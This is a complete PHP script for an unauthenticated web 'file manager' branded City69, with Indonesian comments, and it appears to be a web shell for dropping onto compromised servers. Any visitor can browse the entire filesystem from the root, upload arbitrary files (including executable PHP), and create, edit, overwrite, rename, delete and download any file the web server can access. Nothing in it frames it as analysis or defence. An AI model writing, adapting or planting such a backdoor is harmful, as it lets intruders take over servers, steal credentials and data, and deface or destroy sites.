<?php
error_reporting(E_ALL);
session_start();

// Simpan direktori tempat script ini berada (PHP 4 compatible)
$SCRIPT_DIR = rtrim(realpath(dirname(__FILE__)), '/');

// Gunakan DOCUMENT_ROOT sebagai base path
$ROOT = rtrim(realpath($_SERVER['DOCUMENT_ROOT']), '/');

function safe_path($path)
{
    $real = realpath($path);

    if ($real === false) {
        return false;
    }
    
    return $real;
}

// Fungsi alternatif untuk file_put_contents (PHP 4 compatible)
if (!function_exists('file_put_contents')) {
    function file_put_contents($filename, $data) {
        $fp = @fopen($filename, 'w');
        if (!$fp) return false;
        $bytes = fwrite($fp, $data);
        fclose($fp);
        return $bytes;
    }
}

// Fungsi alternatif untuk scandir (PHP 4 compatible)
if (!function_exists('scandir')) {
    function scandir($dir) {
        $dh = @opendir($dir);
        if (!$dh) return false;
        $files = array();
        while (($file = readdir($dh)) !== false) {
            $files[] = $file;
        }
        closedir($dh);
        sort($files);
        return $files;
    }
}

// Mendapatkan directory yang diminta
$requested_dir = isset($_GET['dir']) ? $_GET['dir'] : $SCRIPT_DIR;

// Coba akses directory yang diminta
$current = safe_path($requested_dir);
$path_error = false;
$error_message = '';

if (!$current) {
    // Jika gagal, tetap di directory sebelumnya atau script directory
    if (isset($_SESSION['last_valid_dir'])) {
        $current = $_SESSION['last_valid_dir'];
    } else {
        $current = $SCRIPT_DIR;
    }
    $path_error = true;
    $error_message = "Cannot Access Directory: " . htmlspecialchars($requested_dir);
} else {
    // Simpan directory yang valid ke session
    $_SESSION['last_valid_dir'] = $current;
}

$msg = '';

/* UPLOAD */
if (isset($_POST['upload'])) {
    if (!empty($_FILES['file']['name'])) {
        $dest = $current . '/' . basename($_FILES['file']['name']);
        if (move_uploaded_file($_FILES['file']['tmp_name'], $dest)) {
            $msg = "File uploaded";
        } else {
            $msg = "Upload failed";
        }
    }
}

/* NEW FILE */
if (isset($_POST['new_file'])) {
    $name = trim($_POST['filename']);

    if ($name !== '') {
        $dest = $current . '/' . $name;
        if (file_put_contents($dest, '') !== false) {
            $msg = "File created";
        } else {
            $msg = "Failed to create file";
        }
    }
}

/* NEW FOLDER */
if (isset($_POST['new_folder'])) {
    $name = trim($_POST['foldername']);

    if ($name !== '') {
        $dest = $current . '/' . $name;
        if (mkdir($dest)) {
            $msg = "Folder created";
        } else {
            $msg = "Failed to create folder";
        }
    }
}

/* DELETE */
if (isset($_GET['delete'])) {

    $target = safe_path($_GET['delete']);

    if ($target) {

        if (is_file($target)) {
            if (unlink($target)) {
                $msg = "File deleted";
            } else {
                $msg = "Failed to delete file";
            }
        }

        if (is_dir($target)) {
            if (@rmdir($target)) {
                $msg = "Folder deleted";
            } else {
                $msg = "Failed to delete folder";
            }
        }
    }
}

/* RENAME */
if (isset($_POST['rename'])) {

    $old = safe_path($_POST['old']);

    if ($old) {

        $new = dirname($old) . '/' . basename($_POST['new']);

        if (rename($old, $new)) {
            $msg = "Renamed";
        } else {
            $msg = "Rename failed";
        }
    }
}

/* SAVE FILE - Redirect back to the same directory after save */
if (isset($_POST['save_file'])) {

    $file = safe_path($_POST['file']);

    if ($file && is_file($file)) {

        if (file_put_contents($file, $_POST['content']) !== false) {
            // Set success message in session
            $_SESSION['save_msg'] = "File saved successfully";
        } else {
            $_SESSION['save_msg'] = "Failed to save file";
        }
    }
    
    // Redirect back to the directory where the file is located (not home)
    $redirect_dir = dirname($file);
    header("Location: ?dir=" . urlencode($redirect_dir));
    exit;
}

/* DOWNLOAD */
if (isset($_GET['download'])) {

    $file = safe_path($_GET['download']);

    if ($file && is_file($file)) {

        header('Content-Type: application/octet-stream');
        header(
            'Content-Disposition: attachment; filename="' .
            basename($file) .
            '"'
        );

        readfile($file);
        exit;
    }
}

// Check for saved message from session
if (isset($_SESSION['save_msg'])) {
    $msg = $_SESSION['save_msg'];
    unset($_SESSION['save_msg']);
}

/* EDIT */
if (isset($_GET['edit'])) {

    $file = safe_path($_GET['edit']);

    if ($file && is_file($file)) {

        $content = htmlspecialchars(
            file_get_contents($file)
        );

        ?>
        <!doctype html>
        <html>
        <head>
            <meta charset="utf-8">
            <title>Edit File</title>
            <style>
                body{
                    font-family: Arial, sans-serif;
                    margin: 20px;
                    background-color: #0a0e12;
                    color: #e4e6eb;
                }
                h2 {
                    color: #e4e6eb;
                }
                textarea {
                    width: 100%;
                    height: 500px;
                    background-color: #1a202c;
                    color: #e4e6eb;
                    border: 1px solid #2d3748;
                    padding: 10px;
                    font-family: monospace;
                }
                button {
                    background-color: #4a5568;
                    color: #e4e6eb;
                    border: 1px solid #4a5568;
                    padding: 8px 12px;
                    border-radius: 4px;
                    cursor: pointer;
                }
                button:hover {
                    background-color: #63b3ed;
                    color: #0a0e12;
                }
                .cancel {
                    background-color: #2d3748;
                    margin-left: 10px;
                }
                .cancel:hover {
                    background-color: #fc8181;
                }
                .save-btn {
                    background-color: #48bb78;
                }
                .save-btn:hover {
                    background-color: #68d391;
                }
            </style>
        </head>
        <body>
            <h2>Edit File: <?php echo htmlspecialchars(basename($file)); ?></h2>
            
            <form method="post">
                <input type="hidden" name="file" value="<?php echo htmlspecialchars($file); ?>">
                <textarea name="content"><?php echo $content; ?></textarea>
                <br><br>
                <button name="save_file" class="save-btn">Save</button>
                <a href="?dir=<?php echo urlencode(dirname($file)); ?>" style="text-decoration: none;">
                    <button type="button" class="cancel">Cancel</button>
                </a>
            </form>
        </body>
        </html>
        <?php
        exit;
    }
}

// Hanya scandir jika path valid dan bisa diakses
$sortedItems = array();
$directories = array();
$files = array();

if (!$path_error && $current) {
    $items = @scandir($current);
    
    if ($items === false) {
        $path_error = true;
        $error_message = "Cannot Access Directory: " . htmlspecialchars($current);
    } else {
        foreach ($items as $item) {
            if ($item === '.' || $item === '..') {
                continue;
            }
            
            $itemPath = $current . '/' . $item;
            
            if (is_dir($itemPath)) {
                $directories[] = $item;
            } else {
                $files[] = $item;
            }
        }
        
        sort($directories);
        sort($files);
        $sortedItems = array_merge($directories, $files);
    }
}

// Breadcrumb
$path = $current;
$path = str_replace("\\", "/", $path);
$paths = explode("/", $path);

// Filter empty values from paths (PHP 4 compatible)
$filtered_paths = array();
foreach ($paths as $p) {
    if ($p !== '') {
        $filtered_paths[] = $p;
    }
}
$paths = $filtered_paths;

?>
<!doctype html>
<html>
<head>
<meta charset="utf-8">
<title>City69 File Manager</title>

<style>
/* DARK THEME - PHP 4 Compatible */
body{
    font-family: Arial, sans-serif;
    margin: 20px;
    background-color: #0a0e12;
    color: #e4e6eb;
}

h2 {
    color: #e4e6eb;
    margin-top: 0;
    margin-bottom: 20px;
}

h3 {
    color: #e4e6eb;
}

table{
    width: 100%;
    border-collapse: collapse;
    background-color: #1a202c;
}

td, th{
    border: 1px solid #2d3748;
    padding: 10px;
}

th {
    background-color: #2d3748;
    text-align: left;
    color: #e4e6eb;
}

tr:hover {
    background-color: #2d3748;
}

a{
    color: #63b3ed;
    text-decoration: none;
}

a:hover {
    text-decoration: underline;
}

button, input[type="text"], input[type="file"] {
    background-color: #2d3748;
    color: #e4e6eb;
    border: 1px solid #4a5568;
    padding: 8px 12px;
    border-radius: 4px;
}

button {
    cursor: pointer;
    background-color: #4a5568;
}

button:hover {
    background-color: #63b3ed;
    color: #0a0e12;
}

.action-bar {
    display: flex;
    gap: 20px;
    flex-wrap: wrap;
    align-items: flex-end;
    margin-bottom: 25px;
    padding: 15px 0;
    border-bottom: 1px solid #2d3748;
}

.action-group {
    display: flex;
    align-items: center;
    gap: 8px;
}

.breadcrumb {
    background-color: #1a202c;
    padding: 12px 15px;
    border-radius: 6px;
    margin: 15px 0;
    font-family: monospace;
    font-size: 14px;
    border-left: 3px solid #63b3ed;
    word-break: break-all;
    border: 1px solid #2d3748;
}

.breadcrumb a {
    color: #63b3ed;
    text-decoration: none;
    margin-right: 5px;
}

.breadcrumb a:hover {
    color: #f1c40f;
}

.breadcrumb strong {
    color: #e4e6eb;
}

.home-link {
    display: inline-block;
    margin: 10px 0;
    padding: 5px 15px;
    background-color: #2d3748;
    border-radius: 4px;
    border: 1px solid #4a5568;
}

.home-link:hover {
    background-color: #4a5568;
    text-decoration: none;
}

.folder-link a {
    color: #fbbf24;
    font-weight: bold;
}

.folder-link a:hover {
    color: #fcd34d;
}

.delete-link {
    color: #fc8181;
}

.delete-link:hover {
    color: #feb2b2;
}

.msg-success {
    background-color: #22543d;
    color: #9ae6b4;
    padding: 10px;
    border-radius: 4px;
    margin-bottom: 15px;
    border-left: 3px solid #48bb78;
    border: 1px solid #2f855a;
}

.error-message {
    background-color: #742a2a;
    color: #fc8181;
    padding: 15px;
    border-radius: 4px;
    margin: 15px 0;
    border-left: 3px solid #fc8181;
    text-align: center;
    font-weight: bold;
    border: 1px solid #9b2c2c;
}

.empty-message {
    text-align: center;
    padding: 40px;
    color: #718096;
}

/* Input placeholder color */
::placeholder {
    color: #718096;
}

/* Scrollbar styling */
::-webkit-scrollbar {
    width: 8px;
    height: 8px;
}
::-webkit-scrollbar-track {
    background: #1a202c;
}
::-webkit-scrollbar-thumb {
    background: #4a5568;
    border-radius: 4px;
}
::-webkit-scrollbar-thumb:hover {
    background: #63b3ed;
}
</style>

</head>
<body>

<h2>City69 File Manager</h2>

<?php if($msg): ?>
<div class="msg-success"><?php echo htmlspecialchars($msg); ?></div>
<?php endif; ?>

<?php if($path_error): ?>
<div class="error-message">
    <?php echo $error_message; ?>
</div>
<?php endif; ?>

<!-- Action Bar -->
<div class="action-bar">
    <form method="post" enctype="multipart/form-data" class="action-group">
        <input type="file" name="file">
        <button name="upload">Upload File</button>
    </form>

    <form method="post" class="action-group">
        <input type="text" name="foldername" placeholder="folder name" size="15">
        <button name="new_folder">Create Folder</button>
    </form>

    <form method="post" class="action-group">
        <input type="text" name="filename" placeholder="file name" size="15">
        <button name="new_file">Create File</button>
    </form>
</div>

<div>
    <a href="?dir=<?php echo urlencode($SCRIPT_DIR); ?>" class="home-link">Home</a>
</div>

<!-- Breadcrumb -->
<div class="breadcrumb">
    <strong>Current Directory:</strong><br>
    <a href="?dir=/">/</a>
    <?php
    $fullPath = '';
    foreach($paths as $index => $pat){
        if(empty($pat)) continue;
        $fullPath .= '/' . $pat;
        echo '<a href="?dir=' . urlencode($fullPath) . '">' . htmlspecialchars($pat) . '</a>/';
    }
    ?>
</div>

<br>

<h3>Directory Contents</h3>

<?php if($path_error): ?>
    <!-- TIDAK MENAMPILKAN TABEL SAMA SEKALI -->
<?php elseif(empty($sortedItems)): ?>
    <div class="empty-message">Directory is empty</div>
<?php else: ?>

<table>
    <thead>
        <tr>
            <th>Name</th>
            <th>Type</th>
            <th>Size</th>
            <th>Actions</th>
        </tr>
    </thead>
    <tbody>

<?php
foreach ($sortedItems as $item) {

    $itemPath = $current . '/' . $item;
    $isDir = is_dir($itemPath);

    echo '<tr>';

    if ($isDir) {
        echo '<td class="folder-link">
                <a href="?dir=' . urlencode($itemPath) . '">' . htmlspecialchars($item) . '</a>
                </td>';
        echo '<td>Directory</td>';
        echo '<td>-</td>';
    } else {
        echo '<td>' . htmlspecialchars($item) . '</td>';
        echo '<td>File</td>';
        echo '<td>' . number_format(filesize($itemPath)) . ' bytes</td>';
    }

    echo '<td>';

    if (!$isDir) {
        echo '<a href="?edit=' . urlencode($itemPath) . '">Edit</a> ';
        echo '<a href="?download=' . urlencode($itemPath) . '">Download</a> ';
    }

    ?>
    <form method="post" style="display:inline;">
        <input type="hidden" name="old" value="<?php echo htmlspecialchars($itemPath); ?>">
        <input type="text" name="new" placeholder="new name" size="10" style="padding: 4px 6px;">
        <button name="rename" style="padding: 4px 6px;">Rename</button>
    </form>
    <?php

    echo '<a href="?dir=' . urlencode($current) . '&delete=' . urlencode($itemPath) . '" 
          onclick="return confirm(\'Delete ' . htmlspecialchars($item) . '?\')" class="delete-link">Delete</a>';

    echo '</td>';
    echo '</tr>';
}
?>

    </tbody>
</table>

<?php endif; ?>

</body>
</html>